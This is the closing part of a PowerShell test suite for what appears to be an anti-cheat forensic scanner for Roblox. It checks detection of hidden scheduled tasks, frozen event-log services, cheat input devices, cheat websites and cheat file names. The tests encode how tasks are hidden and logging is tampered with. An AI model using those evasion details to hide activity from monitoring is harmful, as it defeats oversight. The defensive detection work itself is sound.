    if ($c.Count -eq 6 -and $d -match 'Other Tool; created' -and $d -match 'Some Tool; created .*1 file\(s\) that start by themselves: start\.lua' -and $d -match '\\la; created .*0 file' -and $d -match 'FFlag Manager, a tool that changes settings inside the running game: ' -and $d -match 'Matrix Hub: .*\\m \(' -and $d -match 'KeyAuth\\Debug: loader\.exe' -and $d -cnotmatch 'project|\\game|other|Desktop' -and $w -match '^Cheat or tool software/' -and $w -notmatch 'uncat|Informational') { $true } else { "$($c.Count) | $d | $w" } }
if ($env:OS -eq 'Windows_NT') {
    T executed inputbox 'a mouse box that is not connected any more is found in both lists of Windows, once; a connected one is left to the device scan' {
        . $lib; New-LibContext @{ InputBoxes = $global:InputBoxes; InputBoxTitles = $global:InputBoxTitles }; FInit; $root = 'Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $hk = [Microsoft.Win32.Registry]::CurrentUser
        function Get-PnpDevice { param($InstanceId) [PSCustomObject]@{ Present = ($InstanceId -match 'PID_4001') } }; function Get-PnpDeviceProperty { [PSCustomObject]@{ Data = [datetime]'2026-12-20 10:00' } }
        try {
            foreach ($k in 'Enum\USB\VID_6688&PID_2021\1', 'Enum\USB\VID_9981&PID_4001\2', 'Enum\USB\VID_046D&PID_C08B\3', 'Enum\USB\VID_046D&PID_C08B\HIDFG', 'Enum\USB\ROOT_HUB30\4', 'Control\usbflags\668820210100', 'Control\usbflags\120912340100', 'Control\usbflags\12092FFB0100', 'Control\usbflags\998140010100', 'Enum\USB\VID_1D6B&PID_0104\7', 'Enum\USB\VID_1D6B&PID_0106\8', 'Control\usbflags\1D6B01040100') { $hk.CreateSubKey("$root\$k").Close() }
            foreach ($k in @('VID_046D&PID_C08B&MI_00\1', 'mouse'), @('VID_1D6B&PID_0106\2', 'keyboard'), @('VID_6688&PID_20210\3', 'mouse')) { $q = $hk.CreateSubKey("$root\Enum\HID\$($k[0])"); $q.SetValue('ClassGUID', $(if ($k[1] -eq 'mouse') { '{4d36e96f-e325-11ce-bfc1-08002be10318}' } else { '{4d36e96b-e325-11ce-bfc1-08002be10318}' })); $q.Close() }
            FScanInputBoxes $hk $root
        } finally { $hk.DeleteSubKeyTree($root, $false) }
        $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $d = @($c | ForEach-Object { $_.Detail }) -join "`n"
        $t = @($c | ForEach-Object { $_.Title }) -join "`n"
        if ($c.Count -eq 4 -and $d -match 'KMBox A \[USB\\VID_6688&PID_2021\\1\]; last connected 2026-12-20 10:00' -and $t -match 'Arduino board that says it is from another maker and works as a mouse was connected' -and $d -match 'PID_0106\\8\]; it worked as a keyboard' -and $d -notmatch 'PID_0104' -and $d -match 'Cronus Zen \[12092FFB0100\]; only a second list') { $true } else { "$($c.Count) | $d" } }
    T executed hiddentasks 'a task without its permission record, or with the number 0, is hidden and reported with what it starts; ordinary tasks, folders, dead entries and tasks that the list shows are not' {
        . $lib; New-LibContext; $root = 'Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $hk = [Microsoft.Win32.Registry]::CurrentUser
        try {
            $n = 0; foreach ($t in @('Good', 1, 3), @('Vendor\Update', 1, 1), @('NoIndex', 1, $null), @('Vendor\Ghost', 0, 3), @('Zero', 1, 0), @('Microsoft\Removed', 1, 0, 'nothing'), @('Empty', 0, 3, 'empty'), @('Vendor\Seen', 1, 0)) {
                $n++; $k = $hk.CreateSubKey("$root\Tree\$($t[0])"); $k.SetValue('Id', "{T$n}"); if ($t[1]) { $k.SetValue('SD', [byte[]](1, 0, 4), 'Binary') }; if ($null -ne $t[2]) { $k.SetValue('Index', [int]$t[2], 'DWord') }; $k.Close()
                if ($t[3] -eq 'nothing') { continue }; $k = $hk.CreateSubKey("$root\Tasks\{T$n}"); if ($t[3] -eq 'empty') { $k.Close(); continue }; $k.SetValue('Actions', [byte[]]@([byte[]](3, 0, 12, 0, 0, 0) + [Text.Encoding]::Unicode.GetBytes("Author") + [byte[]](102, 102, 0, 0, 0, 0, 40) + [Text.Encoding]::Unicode.GetBytes("C:\tools\prog$n.exe")), 'Binary'); $k.Close() }
            FScanHiddenTasks $hk $root @{ '\Vendor\Seen' = $true }; $c = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }); $note = @($global:FBag | Where-Object { $_.Kind -eq 'NOTE' } | ForEach-Object { $_.Title }) -join ' '; FScanHiddenTasks $hk "$root\nothing" @{}; $gap = @($global:FBag | Where-Object { $_.Kind -eq 'COVER' }).Count
        } finally { $hk.DeleteSubKeyTree($root, $false) }
        $d = (@($c | ForEach-Object { $_.Detail }) | Sort-Object) -join "`n"; foreach ($x in $c) { Add-Finding 'CHECK' $x.Area $x.Title $x.Detail }
        if ($c.Count -eq 2 -and $d -match '\\Vendor\\Ghost: its permission record is missing; it starts: .*C:\\tools\\prog4\.exe' -and $d -match '\\Zero: its number was set to 0; it starts: .*prog5\.exe' -and $gap -eq 1 -and $note -match '8 task\(s\) compared.*; 2 of them are leftovers of removed tasks that cannot run' -and (Get-FindingWords) -eq 'Hidden start-up/Strong concern, Hidden start-up/Strong concern') { $true } else { "$($c.Count) | $d | $gap | $note | $(Get-FindingWords)" } }
    T executed hiddentasks 'the tasks that Windows shows are read from the task service, and no answer is not the same as none' {
        . $lib; New-LibContext; $a = FShownTasks; function New-Object { param($TypeName, $ComObject) if ($ComObject) { throw 'no' }; Microsoft.PowerShell.Utility\New-Object $TypeName }; $b = FShownTasks
        if ($a.Count -gt 20 -and @($a.Keys | Where-Object { $_ -notlike '\*' }).Count -eq 0 -and $null -eq $b) { $true } else { "$($a.Count) | $b" } }
}
T executed frozen 'a service that says it runs while its threads are frozen is tampering; one single thread is only a note, and an unknown service nothing' {
    $global:SvcFake = @{ EventLog = @('Running', 2); PcaSvc = @('Running', 2); bam = @('Running', 1) }
    function Get-ItemProperty { param($LiteralPath, $ErrorAction) $n = Split-Path -Leaf $LiteralPath; if (-not $global:SvcFake.ContainsKey($n)) { throw 'no' }; [PSCustomObject]@{ Start = $global:SvcFake[$n][1] } }
    function Get-Service { param($Name, $ErrorAction) if (-not $global:SvcFake.ContainsKey($Name)) { throw 'no' }; [PSCustomObject]@{ Status = $global:SvcFake[$Name][0] } }
    function Get-FrozenThreads($n) { if ($n -eq 'EventLog') { @(9, 12) } elseif ($n -eq 'PcaSvc') { @(0, 9) } elseif ($n -eq 'SysMain') { @(1, 20) } else { $null } }; $global:EvidenceSvcState = $null; Test-EvidenceServices; $f = @($global:Findings)
    if ($f.Count -eq 2 -and $f[0].Area -eq 'Tampering evidence' -and $f[0].Detail -eq 'service EventLog: 9 of 12 threads are frozen' -and (Get-FindingInfo $f[0]).Pri -le 2 -and $f[1].Area -eq 'Evidence sources' -and $f[1].Detail -match 'SysMain: 1 of 20' -and (Get-FindingInfo $f[1]).Pri -eq 3) { $true } else { (@($f | ForEach-Object { "$($_.Area) $($_.Detail) $((Get-FindingInfo $_).Pri)" }) -join ' | ') } }
T executed websites 'addresses of cheat websites are found in a browser history, also without a cheat word in them; look-alikes are not' {
    . $lib; New-LibContext @{ CheatHosts = 'one\.test|two\.example' }; FInit; $f = Join-Path $sandbox 'HistorySites'
    $u = 'https://one.test/', 'HTTPS://www.One.test/prices', 'http://shop.two.example/page', 'https://notone.test/', 'https://one.test.example.com/', 'https://example.com/?u=one.test', 'https://one-test.com/'
    Set-Content -LiteralPath $f -Value ($u | ForEach-Object { "id $_ title" }) -Encoding ASCII; $r = FRawStrings $f; $site = @($r.Hits | Where-Object { (FUrlHost $_) -match $global:FCheatSiteRx } | Sort-Object)
    if ($r.Complete -and $site.Count -eq 3 -and $r.Hits.Count -eq 3 -and ($site -join ' ') -match '(?i)www\.one\.test/prices' -and ($site -join ' ') -match 'shop\.two\.example/page') { $true } else { $r.Hits -join ' # ' } }
T executed websites 'the main script and the background scans use the same list of websites, whole names only' {
    . $lib; New-LibContext @{ CheatHosts = $global:CheatHosts }; FInit; $h = @($global:CheatHosts.Split('|') | ForEach-Object { [regex]::Unescape($_) })
    $bad = @($h | Where-Object { $_ -notmatch $global:CheatSiteRx -or $_ -notmatch $global:FCheatSiteRx -or ('www.' + $_) -notmatch $global:CheatSiteRx -or ('x' + $_) -match $global:CheatSiteRx -or ($_ + '.example.com') -match $global:CheatSiteRx }); if ($h.Count -ge 40 -and $bad.Count -eq 0 -and 'google.com' -notmatch $global:CheatSiteRx) { $true } else { "$($h.Count): $($bad -join ', ')" } }
T executed websites 'a program that asked KeyAuth for a licence is a lead, a cheat website in the DNS memory is told apart' {
    foreach ($h in 'keyauth.win', 'api.keyauth.cc') { if ($h -notmatch $global:LicenseHostRx) { return "$h not found" } }; if ('mykeyauth.win' -match $global:LicenseHostRx -or 'keyauth.win.example.com' -match $global:LicenseHostRx) { return 'too wide' }
    Add-Finding 'CHECK' 'Network' 'This PC has just looked up the address of KeyAuth (a service that sells licences: most paid cheats use it, a few honest small programs do too)' 'keyauth.win'; (Get-FindingWords) -eq 'Cheat or tool software/Investigative lead' -and $source.Contains('elseif ($d -match $global:LicenseHostRx)') }
T executed cheatnames 'the new cheats next to Roblox are known by name; programs with ordinary names, and start programs, are not' {
    . $lib; New-LibContext; FInit
    $yes = 'matcha external.exe', 'MatrixHub-External.zip', 'Serotonin External v2.rar', 'photon_external_roblox.exe', 'Seliware.exe', 'ronix.exe', 'zorara', 'roblox external.zip', 'Roblox External', 'roblox-external-esp.exe', 'Roblox External v3 (1).exe', 'roblox_external.zip.lnk', 'FFlag Injector.exe', 'Aimmy.zip'
    $word = 'photon_external.exe', 'Nova External v2.zip', 'Vector External'
    $no = 'matcha.png', 'Vector Magic.exe', 'sync.exe', 'nova launcher.apk', 'Axis Camera Station.exe', 'Photon Engine.zip', 'focus.exe', 'severe weather.pdf', 'external drive.txt', 'Bloxstrap-v2.exe', 'Fishstrap.exe', 'Froststrap.exe', 'Voidstrap.exe', 'BRstrap.exe', 'Masterstrap.exe', 'lumen.dll', 'melatonin guide.pdf', 'Sync External Drive.bat', 'Photon External Assets.zip', 'roblox-external-editor.zip', 'Roblox external monitor fix.txt', 'rsync external.sh'
    $a = @($yes | Where-Object { (FNameSays $_) -ne 'cheat' }); $b = @($no + $word | Where-Object { (FNameSays $_) -eq 'cheat' }); $c = @($no + $word | Where-Object { Test-ToolName ([IO.Path]::GetFileNameWithoutExtension($_)) }); $d = @('matcha external', 'seliware', 'ronix', 'aimmy', 'roblox external', 'Roblox External v3 (1)' | Where-Object { -not (Test-ToolName $_) })
    $e = @($word | Where-Object { (FNameSays $_) -ne 'word' }) + @($no | Where-Object { $_ -match 'external' -and (FNameSays $_) }); $g = @('robocopy C:\a E:\sync external', 'rsync external', 'photon external.exe', '"C:\x\Roblox External Editor\a.exe"' | Where-Object { $_ -match $global:ToolCmdRx }) + @('"C:\x\roblox external\main.exe"', 'python roblox_external.py', 'x.exe matcha external' | Where-Object { $_ -notmatch $global:ToolCmdRx })
    if ($a.Count + $b.Count + $c.Count + $d.Count + $e.Count + $g.Count -eq 0) { $true } else { "missed: $($a -join ', ') | wrongly named: $($b -join ', ') | main script: $($c -join ', ') | main script missed: $($d -join ', ') | words: $($e -join ', ') | command lines: $($g -join ', ')" } }
T executed websites 'a word next to the address of a private chat on Discord is the nickname of a friend and says nothing' {
    . $lib; New-LibContext @{ CheatHosts = 'one\.test' }; FInit; $global:FBag.Clear(); function FBrowserFiles { [PSCustomObject]@{ Browser = 'B'; Path = 'p' } }; function FExists { $true }
    function FRawStrings { [PSCustomObject]@{ Hits = @('https://discord.com/channels/@me/123456Discord|@the_aimbot_king', 'https://ptb.discord.com/channels/@me/9Discord|cheats'); Paths = @(); Complete = $true; Why = '' } }; FScanBrowserHistory; $none = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }).Count
    function FRawStrings { [PSCustomObject]@{ Hits = @('https://discord.com/channels/55/66Discord|#cheats'); Paths = @(); Complete = $true; Why = '' } }; FScanBrowserHistory; $some = @($global:FBag | Where-Object { $_.Kind -eq 'CHECK' }).Count; if ($none -eq 0 -and $some -eq 1) { $true } else { "$none $some" } }
T static inner 'the new checks run in the background with the lists of the main script, and the flags that make a body or a touch larger are known' {
    $t = [string](@($libTree.EndBlock.Statements | Where-Object { $_.Name -eq 'FRun' })[0].Extent.Text); $s = [string](Get-Command Start-BgForensic).Definition
    $t.Contains("'FScanPersistence', 'FScanHiddenTasks'") -and $t.Contains("'FScanOriginFiles', 'FScanCheatFolders', 'FScanInputBoxes'") -and $s.Contains('GameWords = $global:GameWords') -and $s.Contains('CheatHosts = $global:CheatHosts') -and $global:SharedFunctions -contains 'Test-InnerNames' -and $global:SharedFunctions -contains 'Get-InputBox' -and $global:SharedFunctions -contains 'Get-InputBoxKind' -and (Get-FFlagCategory 'DFIntExtentsExpansion') -and (Get-FFlagCategory 'FFlagTouchTransmitterX') }

# ===================== after the first real test as administrator =====================
$script:trayStub = 'function Test-RobloxRunning([switch]$Fresh) { $true }; function Test-GameWindow { if ($global:WinStates.Count -gt 1) { return $global:WinStates.Dequeue() }; return $global:WinStates.Peek() }; function Write-Banner($l) { $script:said += @($l) }'
T executed tray 'a Roblox that only waits next to the clock is not an open game: the player is asked again' {
    . ([scriptblock]::Create($script:trayStub)); $script:said = @(); $global:GameWindowSeen = $false; $global:WinStates = New-Object System.Collections.Queue; foreach ($x in $false, $true) { $global:WinStates.Enqueue($x) }
    1..3 | ForEach-Object { $global:Answers.Enqueue('') }; Wait-RobloxOpen; $r = ($global:Answers.Count -eq 1 -and $global:GameWindowSeen -and ($script:said -join ' ') -match 'YOUR GAME IS NOT OPEN YET\. Roblox is only waiting next to the clock' -and $global:TestNotes.Count -eq 0); $global:GameWindowSeen = $false; $r }
T executed tray 'where no window can be found nobody gets stuck: the third time goes on, and staff are told' {
    . ([scriptblock]::Create($script:trayStub)); $script:said = @(); $global:GameWindowSeen = $false; $global:WinStates = New-Object System.Collections.Queue; $global:WinStates.Enqueue($false)
    1..4 | ForEach-Object { $global:Answers.Enqueue('') }; Wait-RobloxOpen; $global:Answers.Count -eq 1 -and -not $global:GameWindowSeen -and ($global:TestNotes -join ' ') -match 'no window of it was found' }
T executed tray 'the game is the Roblox with a window; without any window every Roblox counts, and at the end all of them are compared' {
    function Get-Process { $script:rbxNow | ForEach-Object { [PSCustomObject]@{ Id = $_[0]; MainWindowHandle = [IntPtr]$_[1] } } }
    $script:rbxNow = @(@(10, 0), @(11, 77)); $a = (Get-RobloxPids -Game) -join ','; $b = (Get-RobloxPids) -join ','; $w = Test-GameWindow; $script:rbxNow = @(, @(10, 0)); $c = (Get-RobloxPids -Game) -join ','; $v = Test-GameWindow; $script:rbxNow = @(); $d = @(Get-RobloxPids -Game).Count
    if ($a -eq '11' -and $b -eq '10,11' -and $w -and $c -eq '10' -and -not $v -and $d -eq 0) { $true } else { "$a | $b | $w | $c | $v | $d" } }
T static tray 'a game that closed while the start files were saved is noticed even when Roblox still waits next to the clock' {
    $source.Contains("if (-not (Test-RobloxRunning -Fresh) -or (`$global:GameWindowSeen -and -not (Test-GameWindow))) {`n        # it crashed or was closed while the start files were being saved.") -and $source.Contains('$global:MatchRobloxPids = @(Get-RobloxPids -Game)') }
if ($env:OS -eq 'Windows_NT') {
    T executed undo 'the list of open changes is written and deleted through its full path, and one that only holds a name is thrown away at the next start' {
        . ([scriptblock]::Create($script:pendingFns)); $global:PendingKey = 'HKCU:\Software\RecRulesTest_' + [guid]::NewGuid().ToString('N'); $global:AllowSystemChanges = $true
        function New-Item { throw 'the folder above may not be opened' }; function Remove-Item { throw 'the folder above may not be opened' }; function New-ItemProperty { throw 'no' }; function Get-AuditNumber { throw 'nothing is to be put back' }
        try {
            Save-Pending 'Slots' ([string[]]@('a', 'b', 'c')) 'MultiString'; Save-Pending 'Audit' 2; Save-Pending 'Etw' 'x' 'String'; $v = Read-Pending; $a = '{0} {1} {2} {3}' -f ($v['Slots'] -join '+'), $v['Audit'], $v['Audit'].GetType().Name, $v['Etw']
            Clear-Pending 'Slots', 'Nothing'; $v = Read-Pending; $b = @($v.Keys | Sort-Object) -join '+'; Clear-Pending 'Audit', 'Etw'; $c = Test-Path -LiteralPath $global:PendingKey
            Save-Pending 'Audit' 1; $k = [Microsoft.Win32.Registry]::CurrentUser.OpenSubKey($global:PendingKey.Substring(6), $true); $k.DeleteValue('Audit'); $k.Close(); $d = Test-Path -LiteralPath $global:PendingKey
            $global:AllowSystemChanges = $false; Restore-LeftoverChanges; $e = Test-Path -LiteralPath $global:PendingKey; $global:AllowSystemChanges = $true; Restore-LeftoverChanges; $f = Test-Path -LiteralPath $global:PendingKey
            if ($a -eq 'a+b+c 2 Int32 x' -and $b -eq 'Audit+Etw+Owner' -and -not $c -and $d -and $e -and -not $f -and $global:TestNotes.Count -eq 0) { $true } else { "$a | $b | $c | $d | $e | $f | $($global:TestNotes -join ' ')" }
        } finally { try { [Microsoft.Win32.Registry]::CurrentUser.DeleteSubKeyTree($global:PendingKey.Substring(6), $false) } catch {} } }
}
T executed guardlog 'a small Windows program that this script itself starts is no sign, even when it ended before its path could be read; the same name started by another program is one' {
    function Get-ProcessAuditEvents {}; function Test-ProtectedLocation($l) { $l -eq 'Windows' }
    function Get-ProcVerdict($n, $p) { $w = ($p -like 'C:\Windows\*'); [PSCustomObject]@{ Class = $(if ($w) { 'Windows' } else { 'Unreadable' }); Verified = $w; Unreadable = (-not $p); Mismatch = $false; Reason = 'r'; Location = $(if ($w) { 'Windows' } else { 'unknown' }); Path = $p; Signer = '' } }
    $names = 'tasklist', 'taskkill', 'logman', 'tracerpt', 'pnputil', 'reg', 'netsh', 'auditpol', 'fsutil', 'bcdedit', 'wevtutil'
    Use-Guard { $i = 950; foreach ($n in $names) { New-GProc (++$i) $PID ($n + '.exe') '' 1 }; New-GProc 980 $PID 'tool.exe' '' 2; New-GProc 990 100 'tasklist.exe' '' 3 } @((New-SProc 100 1 'explorer.exe' 'C:\Windows\explorer.exe'), (New-SProc $PID 100 'powershell.exe' 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'))
    Convert-GuardLog; $got = @($global:Findings | Where-Object { $_.Kind -eq 'RULE' } | ForEach-Object { if ($_.Detail -match 'number (\d+)') { $Matches[1] } } | Sort-Object) -join ','; if ($got -eq '980,990') { $true } else { $got } }

# ===================== the Autoruns window showed a box with "Usage" instead of the list =====================
T executed autoruns 'the Autoruns window is started without options; the copy that the script downloaded is closed and deleted afterwards, a copy of the player is not touched' {
    . (Use-Steps 'Step-Autoruns-OnCamera'); function Section {}; function Write-Banner {}; function Get-FileSha { 'X' }; $script:go = @(); $script:there = @(); $global:AutorunsWindowDir = $null
    function Start-Process { param($FilePath, $ArgumentList, $ErrorAction) $script:go += ('{0}|{1}|{2}' -f (Split-Path -Leaf $FilePath), [string]$ArgumentList, (Test-Path -LiteralPath $FilePath)) }
    function Get-SysinternalsTool($u, $f) { $e = Join-Path $f 'autoruns64.exe'; [IO.File]::WriteAllText($e, 'x'); [PSCustomObject]@{ Path = $e; Hold = (New-Object IO.MemoryStream); Sha256 = 'X' } }
    function New-FakeWindow($path) { $o = [PSCustomObject]@{ Path = $path; Killed = $false }; $o | Add-Member ScriptMethod Kill { $this.Killed = $true }; $o | Add-Member ScriptMethod WaitForExit { param($ms) $true }; $o }
    $own = Join-Path $env:TEMP ('RecAutoruns_window_{0}' -f $PID); $mine = Join-Path $sandbox 'player tools'; [void][IO.Directory]::CreateDirectory($mine); $his = Join-Path $mine 'autoruns64.exe'; [IO.File]::WriteAllText($his, 'y')
    $script:wins = @((New-FakeWindow (Join-Path $own 'autoruns64.exe')), (New-FakeWindow $his)); function Get-Process { $script:wins }; function Pause-ForCamera { $script:there += (Test-Path -LiteralPath (Join-Path $own 'autoruns64.exe')) }
    function Get-UserFolders {}; Step-Autoruns-OnCamera; $a = '{0} {1} {2} {3} {4}' -f $script:go[0], $script:there[0], (Test-Path -LiteralPath $own), $script:wins[0].Killed, $script:wins[1].Killed
    $script:wins[0].Killed = $false; function Get-UserFolders { $mine }; function Get-MicrosoftFileProblem { '' }; Step-Autoruns-OnCamera; $b = '{0} {1} {2} {3}' -f $script:go[1], (Test-Path -LiteralPath $his), $script:wins[0].Killed, $script:wins[1].Killed
    if ($a -eq 'autoruns64.exe||True True False True False' -and $b -eq 'autoruns64.exe||True True False False' -and $null -eq $global:AutorunsWindowDir) { $true } else { "$a / $b / $($global:AutorunsWindowDir)" } }
T static autoruns 'the downloaded Autoruns window is also cleared away when a run stops early, and nothing starts it with the old option' {
    $m = $source.Substring($source.IndexOf('# RUN / MAIN ORCHESTRATION')); $f = $m.IndexOf("`nfinally {"); $f -gt 0 -and $m.IndexOf('try { Remove-AutorunsWindow } catch {}', $f) -gt 0 -and $source -match '\$global:AutorunsWindowDir = \$null; \$global:AutorunsText' -and $source -notmatch "FilePath \`$exe -ArgumentList '-accepteula'" }
T executed libhistory 'the Autoruns copy for the window is not reported as a deleted program either; any other file in such a folder is' {
    . $lib; $t = 'C:\Users\a\AppData\Local\Temp\'; (FIsInstallerNoise ($t + 'RecAutoruns_window_1234\autoruns64.exe')) -and -not (FIsInstallerNoise ($t + 'RecAutoruns_window_1234\tool.exe')) -and -not (FIsInstallerNoise ($t + 'RecAutoruns_window_x\autoruns64.exe')) -and -not (FIsInstallerNoise 'C:\Users\a\Downloads\RecAutoruns_window_1234\autoruns64.exe') }

# ---- measured: packaging the tester's real artifact copies (only when RECTEST_ARTIFACTS points at a folder holding artifacts\start|end\Prefetch|Recent) ----
if ($env:RECTEST_ARTIFACTS -and (Test-Path -LiteralPath $env:RECTEST_ARTIFACTS)) {
    $global:EvidenceZips = New-Object System.Collections.ArrayList
    $bd = Join-Path $sandbox 'bench'; New-Item -ItemType Directory $bd -Force | Out-Null
    Copy-Item -LiteralPath $env:RECTEST_ARTIFACTS -Destination (Join-Path $bd 'artifacts') -Recurse
    $before = @(Get-ChildItem $bd -Recurse -File).Count; $beforeBytes = (Get-ChildItem $bd -Recurse -File | Measure-Object Length -Sum).Sum
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $recs = @(@('start\Prefetch','1_PREFETCH_at_START.zip'), @('start\Recent','2_RECENT_ITEMS_at_START.zip'), @('end\Prefetch','3_PREFETCH_at_END.zip'), @('end\Recent','4_RECENT_ITEMS_at_END.zip')) | ForEach-Object { Pack-EvidenceZip $bd ('artifacts\' + $_[0]) $_[1] 'w' 's' }
    $sw.Stop(); $packT = $sw.Elapsed.TotalSeconds
    $zipOld = Join-Path $sandbox 'bench_old.zip'; $zipNew = Join-Path $sandbox 'bench_new.zip'
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); Add-FilesToZip $zipNew $bd (Get-ChildItem $bd -Recurse -File); $sw.Stop(); $zipT = $sw.Elapsed.TotalSeconds
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $eh = Get-ZipEntryHashes $zipNew; $sw.Stop(); $hashT = $sw.Elapsed.TotalSeconds
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $chk = Test-EvidenceZipsInPackage $zipNew; $sw.Stop(); $chkT = $sw.Elapsed.TotalSeconds
    Write-Output ('BENCH real artifacts: {0} loose files ({1:N1} MB) -> {2} zips verified {3}/4; pack+hash+read-back {4:N1} s; outer zip {5:N1} MB with {6} entries ({7:N1} s); entry hashing {8:N1} s; evidence-zip check {9:N1} s, problems {10}  [{11} {12}, Linux]' -f $before, ($beforeBytes/1MB), @($recs).Count, @($recs | Where-Object Status -eq 'VERIFIED').Count, $packT, ((Get-Item $zipNew).Length/1MB), @($eh.Keys).Count, $zipT, $hashT, $chkT, $chk.Problems, $PSVersionTable.PSEdition, $PSVersionTable.PSVersion)
    $loose = @(Get-ChildItem $bd -Recurse -File | Where-Object { $_.FullName -notmatch 'EVIDENCE_ZIPS' }).Count
    Write-Output ('BENCH real artifacts: loose files left outside EVIDENCE_ZIPS: {0}; files recorded in the 4 lists: {1}' -f $loose, ((@($recs | Measure-Object Files -Sum).Sum)))
    # the old layout for comparison: one entry per file
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $old = Join-Path $sandbox 'bench_loose'; Copy-Item -LiteralPath $env:RECTEST_ARTIFACTS -Destination (Join-Path $old 'artifacts') -Recurse; $zl = Join-Path $sandbox 'bench_loose.zip'; Add-FilesToZip $zl $old (Get-ChildItem $old -Recurse -File); $ehl = Get-ZipEntryHashes $zl; $sw.Stop()
    Write-Output ('BENCH old layout for comparison: {0} entries, zip + entry hashing {1:N1} s, zip {2:N1} MB' -f @($ehl.Keys).Count, $sw.Elapsed.TotalSeconds, ((Get-Item $zl).Length/1MB))
}

# ---- measured: the one-zip layout on the same real artifact copies ----
if ($env:RECTEST_ARTIFACTS -and (Test-Path -LiteralPath $env:RECTEST_ARTIFACTS)) {
    $global:EvidenceInnerZips = $false; $global:EvidenceZips = New-Object System.Collections.ArrayList
    $bd1 = Join-Path $sandbox 'bench1'; New-Item -ItemType Directory $bd1 -Force | Out-Null
    Copy-Item -LiteralPath $env:RECTEST_ARTIFACTS -Destination (Join-Path $bd1 'artifacts') -Recurse
    $n0 = @(Get-ChildItem $bd1 -Recurse -File).Count
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $recs1 = @(@('start\Prefetch','1_PREFETCH_at_START.zip'), @('start\Recent','2_RECENT_ITEMS_at_START.zip'), @('end\Prefetch','3_PREFETCH_at_END.zip'), @('end\Recent','4_RECENT_ITEMS_at_END.zip')) | ForEach-Object { Pack-EvidenceZip $bd1 ('artifacts\' + $_[0]) $_[1] 'w' 's' }
    $sw.Stop(); $listT = $sw.Elapsed.TotalSeconds
    $z1 = Join-Path $sandbox 'bench1.zip'
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); Add-FilesToZip $z1 $bd1 (Get-ChildItem $bd1 -Recurse -File); $sw.Stop(); $zipT1 = $sw.Elapsed.TotalSeconds
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $eh1 = Get-ZipEntryHashes $z1; $sw.Stop(); $hashT1 = $sw.Elapsed.TotalSeconds
    $sw = [System.Diagnostics.Stopwatch]::StartNew(); $chk1 = Test-EvidenceZipsInPackage $z1 $eh1; $sw.Stop()
    Write-Output ('BENCH one-zip layout on real artifacts: {0} files; hash+list {1:N1} s; package zip {2:N1} s ({3:N1} MB, {4} entries); entry hashing {5:N1} s; evidence check reusing those hashes {6:N2} s, problems {7}, statuses {8}  [{9} {10}, Linux]' -f $n0, $listT, $zipT1, ((Get-Item $z1).Length/1MB), @($eh1.Keys).Count, $hashT1, $sw.Elapsed.TotalSeconds, $chk1.Problems, ((@($recs1 | ForEach-Object Status)) -join ','), $PSVersionTable.PSEdition, $PSVersionTable.PSVersion)
    $global:EvidenceInnerZips = $true
}

} finally {
    $env:LOCALAPPDATA = $savedLocal; $env:TEMP = $savedTemp; $env:ProgramFiles = $savedPf; ${env:ProgramFiles(x86)} = $savedPf86
    Microsoft.PowerShell.Management\Remove-Item -LiteralPath $sandbox -Recurse -Force -ErrorAction SilentlyContinue
}
$all = @($script:Results); $fail = @($all | Where-Object { -not $_.Passed })
$ex = @($all | Where-Object Kind -eq 'executed'); $st = @($all | Where-Object Kind -eq 'static')
foreach ($f in $fail) { Write-Output ('FAIL [{0}] {1}: {2}' -f $f.Group, $f.Name, $f.Message) }
Write-Output ('executed: {0}/{1} passed; static: {2}/{3} passed; total {4}/{5}' -f @($ex | Where-Object Passed).Count, $ex.Count, @($st | Where-Object Passed).Count, $st.Count, ($all.Count - $fail.Count), $all.Count)
Write-Output ('PowerShell {0} {1}; OS {2}' -f $PSVersionTable.PSVersion, $PSVersionTable.PSEdition, [Environment]::OSVersion.VersionString)
if ($ResultPath) { [PSCustomObject]@{ PowerShell = [string]$PSVersionTable.PSVersion; Edition = [string]$PSVersionTable.PSEdition; OS = [Environment]::OSVersion.VersionString; ScriptSha256 = (Get-FileHash -LiteralPath $Script).Hash; Total = $all.Count; Failed = $fail.Count; Results = $all } | ConvertTo-Json -Depth 4 | Set-Content -LiteralPath $ResultPath }
if ($fail.Count) { exit 1 }
